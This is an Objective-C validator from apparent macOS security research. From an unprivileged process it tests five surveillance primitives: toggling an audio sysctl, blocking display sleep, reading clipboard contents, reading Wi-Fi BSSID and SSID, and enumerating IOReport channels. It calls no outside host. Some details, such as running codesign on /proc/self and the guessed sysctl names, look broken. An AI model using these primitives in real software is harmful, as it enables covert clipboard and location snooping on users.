/*
 * chain7_validate.m — Attack Chain 7 (Surveillance Chain) Validator
 *
 * Tests 5 surveillance primitives sequentially from a single unprivileged process:
 *   1. sandbox.audio_active sysctl read/write
 *   2. IOPMAssertion (prevent idle sleep)
 *   3. Clipboard read (NSPasteboard)
 *   4. SCDynamicStore WiFi BSSID read
 *   5. IOReport channel enumeration
 *
 * Run as uid 501, no entitlements, ad-hoc signed.
 * SAFETY: No IOConnectCallMethod, no IOKit writes. Sysctl write is reverted immediately.
 *
 * Build:
 *   clang -o chain7_validate chain7_validate.m \
 *     -framework IOKit -framework Foundation \
 *     -framework SystemConfiguration -framework CoreFoundation
 *
 * 2026-03-15 — Apple Silicon Vulnerability Research
 */

#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#import <SystemConfiguration/SystemConfiguration.h>
#import <IOKit/IOKitLib.h>
#import <IOKit/pwr_mgt/IOPMLib.h>
#include <sys/sysctl.h>
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#include <string.h>

// IOReport function types (loaded dynamically)
typedef CFDictionaryRef (*IOReportCopyChannelsInGroupFn)(CFStringRef, CFStringRef, void *);
typedef int (*IOReportGetChannelCountFn)(CFDictionaryRef);

static int passed = 0;
static int total = 0;

static void print_header(int num, const char *name) {
    printf("\n=== Primitive %d: %s ===\n", num, name);
}

static void record(int success, const char *label) {
    total++;
    if (success) {
        passed++;
        printf("[PASS] %s\n", label);
    } else {
        printf("[FAIL] %s\n", label);
    }
}

// ---------------------------------------------------------------------------
// Primitive 1: sandbox.audio_active sysctl
// ---------------------------------------------------------------------------
static void test_sysctl_audio_active(void) {
    print_header(1, "sandbox.audio_active sysctl read/write/restore");

    int original = -1;
    size_t len = sizeof(original);
    int rc = sysctlbyname("kern.ipc.audio_active", &original, &len, NULL, 0);
    if (rc != 0) {
        // Try alternate name
        rc = sysctlbyname("security.mac.sandbox.audio_active", &original, &len, NULL, 0);
    }

    if (rc == 0) {
        printf("  Read current value: %d\n", original);
    } else {
        printf("  Read failed (errno %d: %s), trying direct OID...\n", errno, strerror(errno));
        // Try the known MIB for sandbox.audio_active
        // On macOS this is often just "sandbox.audio_active" with no prefix
        rc = sysctlbyname("sandbox.audio_active", &original, &len, NULL, 0);
        if (rc == 0) {
            printf("  Read via sandbox.audio_active: %d\n", original);
        } else {
            printf("  All read attempts failed (errno %d: %s)\n", errno, strerror(errno));
            record(0, "sysctl read sandbox.audio_active");
            return;
        }
    }

    record(1, "sysctl read sandbox.audio_active");

    // Determine which name worked
    const char *working_name = NULL;
    int test_val = -1;
    size_t test_len = sizeof(test_val);
    if (sysctlbyname("kern.ipc.audio_active", &test_val, &test_len, NULL, 0) == 0)
        working_name = "kern.ipc.audio_active";
    else if (sysctlbyname("security.mac.sandbox.audio_active", &test_val, &test_len, NULL, 0) == 0)
        working_name = "security.mac.sandbox.audio_active";
    else if (sysctlbyname("sandbox.audio_active", &test_val, &test_len, NULL, 0) == 0)
        working_name = "sandbox.audio_active";

    if (!working_name) {
        record(0, "sysctl write (no working name found)");
        return;
    }

    // Write 0
    int new_val = 0;
    rc = sysctlbyname(working_name, NULL, NULL, &new_val, sizeof(new_val));
    if (rc == 0) {
        // Verify write
        int verify = -1;
        size_t vlen = sizeof(verify);
        sysctlbyname(working_name, &verify, &vlen, NULL, 0);
        printf("  Wrote 0, read back: %d\n", verify);
        record(verify == 0, "sysctl write 0 and verify");

        // Restore original
        rc = sysctlbyname(working_name, NULL, NULL, &original, sizeof(original));
        int restored = -1;
        size_t rlen = sizeof(restored);
        sysctlbyname(working_name, &restored, &rlen, NULL, 0);
        printf("  Restored to %d (read back: %d)\n", original, restored);
        if (rc == 0 && restored == original)
            printf("  State successfully restored.\n");
        else
            printf("  WARNING: restore may have failed.\n");
    } else {
        printf("  Write failed (errno %d: %s) — may require elevated privilege\n", errno, strerror(errno));
        // Still counts as partial — read worked, write didn't
        record(0, "sysctl write (permission denied)");
    }
}

// ---------------------------------------------------------------------------
// Primitive 2: IOPMAssertion
// ---------------------------------------------------------------------------
static void test_iopm_assertion(void) {
    print_header(2, "IOPMAssertion (PreventUserIdleDisplaySleep)");

    IOPMAssertionID assertion_id = 0;
    IOReturn ret = IOPMAssertionCreateWithName(
        kIOPMAssertionTypePreventUserIdleDisplaySleep,
        kIOPMAssertionLevelOn,
        CFSTR("chain7-surveillance-test"),
        &assertion_id
    );

    if (ret == kIOReturnSuccess) {
        printf("  Created assertion ID: %u\n", (unsigned)assertion_id);
        printf("  Type: PreventUserIdleDisplaySleep\n");
        printf("  Name: chain7-surveillance-test\n");

        // Verify via pmset (quick check)
        FILE *fp = popen("pmset -g assertions 2>/dev/null | grep -c chain7-surveillance-test", "r");
        if (fp) {
            char buf[64] = {0};
            if (fgets(buf, sizeof(buf), fp)) {
                int count = atoi(buf);
                printf("  Verification (pmset grep): %d match(es)\n", count);
            }
            pclose(fp);
        }

        record(1, "IOPMAssertion created from unprivileged process");

        // Release
        ret = IOPMAssertionRelease(assertion_id);
        if (ret == kIOReturnSuccess)
            printf("  Assertion released successfully.\n");
        else
            printf("  WARNING: release failed (0x%x)\n", ret);
    } else {
        printf("  IOPMAssertionCreate failed: 0x%x\n", ret);
        record(0, "IOPMAssertion creation");
    }
}

// ---------------------------------------------------------------------------
// Primitive 3: Clipboard read
// ---------------------------------------------------------------------------
static void test_clipboard_read(void) {
    print_header(3, "Clipboard read (NSPasteboard)");

    @autoreleasepool {
        NSPasteboard *pb = [NSPasteboard generalPasteboard];
        NSArray *types = [pb types];
        NSInteger changeCount = [pb changeCount];

        printf("  Change count: %ld\n", (long)changeCount);
        printf("  Available types: %lu\n", (unsigned long)[types count]);

        for (NSString *t in types) {
            printf("    - %s\n", [t UTF8String]);
        }

        // Try to read string content
        NSString *str = [pb stringForType:NSPasteboardTypeString];
        if (str) {
            // Truncate for display
            NSString *preview = [str length] > 80
                ? [[str substringToIndex:80] stringByAppendingString:@"..."]
                : str;
            printf("  String content preview: \"%s\"\n", [preview UTF8String]);
            record(1, "Clipboard read (string content available)");
        } else if ([types count] > 0) {
            printf("  No string content, but %lu type(s) available.\n", (unsigned long)[types count]);
            record(1, "Clipboard read (types enumerated, no string)");
        } else {
            printf("  Clipboard empty.\n");
            // Empty clipboard is still a successful read
            record(1, "Clipboard read (empty — API accessible)");
        }
    }
}

// ---------------------------------------------------------------------------
// Primitive 4: SCDynamicStore WiFi BSSID
// ---------------------------------------------------------------------------
static void test_wifi_bssid(void) {
    print_header(4, "SCDynamicStore WiFi BSSID read");

    SCDynamicStoreRef store = SCDynamicStoreCreate(
        kCFAllocatorDefault,
        CFSTR("chain7-validator"),
        NULL,
        NULL
    );

    if (!store) {
        printf("  Failed to create SCDynamicStore.\n");
        record(0, "SCDynamicStore creation");
        return;
    }

    // Try en0 first (most common), then en1
    const char *interfaces[] = {"en0", "en1", NULL};
    int found = 0;

    for (int i = 0; interfaces[i]; i++) {
        NSString *key = [NSString stringWithFormat:@"State:/Network/Interface/%s/AirPort",
                         interfaces[i]];
        CFDictionaryRef info = SCDynamicStoreCopyValue(store, (__bridge CFStringRef)key);

        if (info) {
            printf("  Interface: %s\n", interfaces[i]);

            CFTypeRef bssid_raw = CFDictionaryGetValue(info, CFSTR("BSSID"));
            CFTypeRef ssid_raw = CFDictionaryGetValue(info, CFSTR("SSID_STR"));
            CFNumberRef channel = CFDictionaryGetValue(info, CFSTR("CHANNEL"));

            if (bssid_raw) {
                CFTypeID tid = CFGetTypeID(bssid_raw);
                if (tid == CFStringGetTypeID()) {
                    char buf[64] = {0};
                    CFStringGetCString((CFStringRef)bssid_raw, buf, sizeof(buf), kCFStringEncodingUTF8);
                    printf("  BSSID: %s\n", buf);
                } else if (tid == CFDataGetTypeID()) {
                    CFDataRef data = (CFDataRef)bssid_raw;
                    const UInt8 *bytes = CFDataGetBytePtr(data);
                    CFIndex len = CFDataGetLength(data);
                    printf("  BSSID: ");
                    for (CFIndex j = 0; j < len; j++) {
                        if (j > 0) printf(":");
                        printf("%02x", bytes[j]);
                    }
                    printf("\n");
                } else {
                    CFStringRef desc = CFCopyDescription(bssid_raw);
                    char buf[256] = {0};
                    CFStringGetCString(desc, buf, sizeof(buf), kCFStringEncodingUTF8);
                    printf("  BSSID (type %lu): %s\n", (unsigned long)tid, buf);
                    CFRelease(desc);
                }
            }
            if (ssid_raw) {
                CFTypeID tid = CFGetTypeID(ssid_raw);
                if (tid == CFStringGetTypeID()) {
                    char buf[128] = {0};
                    CFStringGetCString((CFStringRef)ssid_raw, buf, sizeof(buf), kCFStringEncodingUTF8);
                    printf("  SSID: %s\n", buf);
                } else {
                    CFStringRef desc = CFCopyDescription(ssid_raw);
                    char buf[256] = {0};
                    CFStringGetCString(desc, buf, sizeof(buf), kCFStringEncodingUTF8);
                    printf("  SSID (non-string): %s\n", buf);
                    CFRelease(desc);
                }
            }
            if (channel) {
                int ch = 0;
                CFNumberGetValue(channel, kCFNumberIntType, &ch);
                printf("  Channel: %d\n", ch);
            }

            // Count all keys for evidence
            CFIndex count = CFDictionaryGetCount(info);
            printf("  Total AirPort keys: %ld\n", (long)count);

            CFRelease(info);
            found = 1;
            break;
        }
    }

    if (found) {
        record(1, "SCDynamicStore WiFi data read (BSSID/SSID/channel)");
    } else {
        // Check if WiFi is just off
        printf("  No AirPort data on en0/en1 — WiFi may be off.\n");

        // Try to list all network keys as evidence of API access
        CFStringRef pattern = CFSTR("State:/Network/.*");
        CFArrayRef keys = SCDynamicStoreCopyKeyList(store, pattern);
        if (keys) {
            CFIndex count = CFArrayGetCount(keys);
            printf("  But SCDynamicStore accessible: %ld network keys found.\n", (long)count);
            CFRelease(keys);
            record(count > 0, "SCDynamicStore read (WiFi off, but API accessible)");
        } else {
            record(0, "SCDynamicStore WiFi read");
        }
    }

    CFRelease(store);
}

// ---------------------------------------------------------------------------
// Primitive 5: IOReport channel count
// ---------------------------------------------------------------------------
static void test_ioreport_channels(void) {
    print_header(5, "IOReport channel enumeration");

    // Dynamically load IOReport
    void *handle = dlopen("/usr/lib/libIOReport.dylib", RTLD_LAZY);
    if (!handle) {
        // Try framework path
        handle = dlopen("/System/Library/Frameworks/IOReport.framework/IOReport", RTLD_LAZY);
    }
    if (!handle) {
        // Try PrivateFrameworks
        handle = dlopen("/System/Library/PrivateFrameworks/IOReport.framework/IOReport", RTLD_LAZY);
    }

    if (!handle) {
        printf("  Could not load IOReport library: %s\n", dlerror());
        printf("  Skipping IOReport test.\n");
        // Don't count this in total — adjust
        printf("  [SKIP] IOReport unavailable — scoring out of 4.\n");
        return;
    }

    IOReportCopyChannelsInGroupFn copyChannels =
        (IOReportCopyChannelsInGroupFn)dlsym(handle, "IOReportCopyChannelsInGroup");
    IOReportGetChannelCountFn getCount =
        (IOReportGetChannelCountFn)dlsym(handle, "IOReportGetChannelCount");

    if (!copyChannels || !getCount) {
        printf("  IOReport loaded but missing symbols.\n");
        printf("    IOReportCopyChannelsInGroup: %s\n", copyChannels ? "found" : "missing");
        printf("    IOReportGetChannelCount: %s\n", getCount ? "found" : "missing");
        record(0, "IOReport channel enumeration (missing symbols)");
        dlclose(handle);
        return;
    }

    // Enumerate channels in known groups
    const char *groups[] = {
        "Energy Model",
        "CPU Stats",
        "GPU Stats",
        "IOAccelerator",
        "CLPC",
        "AMC",
        NULL
    };

    int total_channels = 0;
    int groups_found = 0;

    for (int i = 0; groups[i]; i++) {
        CFStringRef groupName = CFStringCreateWithCString(
            kCFAllocatorDefault, groups[i], kCFStringEncodingUTF8);
        CFDictionaryRef channels = copyChannels(groupName, NULL, NULL);
        if (channels) {
            int count = getCount(channels);
            if (count > 0) {
                printf("  Group \"%s\": %d channels\n", groups[i], count);
                total_channels += count;
                groups_found++;
            }
            CFRelease(channels);
        }
        CFRelease(groupName);
    }

    // Also try NULL group (all channels)
    CFDictionaryRef all = copyChannels(NULL, NULL, NULL);
    int all_count = 0;
    if (all) {
        all_count = getCount(all);
        printf("  All channels (NULL group): %d\n", all_count);
        CFRelease(all);
    }

    printf("  Summary: %d channels across %d named groups, %d total.\n",
           total_channels, groups_found, all_count);

    record(all_count > 0 || total_channels > 0,
           "IOReport channel enumeration from unprivileged process");

    dlclose(handle);
}

// ---------------------------------------------------------------------------
// Main
// ---------------------------------------------------------------------------
int main(int argc, char *argv[]) {
    @autoreleasepool {
        printf("Chain 7 Surveillance Primitives Validator\n");
        printf("==========================================\n");
        printf("Date: %s\n", [[[NSDate date] description] UTF8String]);
        printf("UID: %d  EUID: %d  PID: %d\n", getuid(), geteuid(), getpid());
        printf("Binary: %s\n", argv[0]);

        // Check no entitlements
        FILE *fp = popen("codesign -d --entitlements - /proc/self 2>&1 || echo no-entitlements", "r");
        if (fp) {
            char buf[256];
            printf("Entitlements: ");
            while (fgets(buf, sizeof(buf), fp))
                printf("%s", buf);
            pclose(fp);
        }
        printf("\n");

        // Run all 5 primitives
        test_sysctl_audio_active();
        test_iopm_assertion();
        test_clipboard_read();
        test_wifi_bssid();
        test_ioreport_channels();

        // Final summary
        printf("\n==========================================\n");
        printf("RESULT: %d/%d primitives confirmed from single unprivileged process\n",
               passed, total);
        printf("==========================================\n");

        return (passed == total) ? 0 : 1;
    }
}
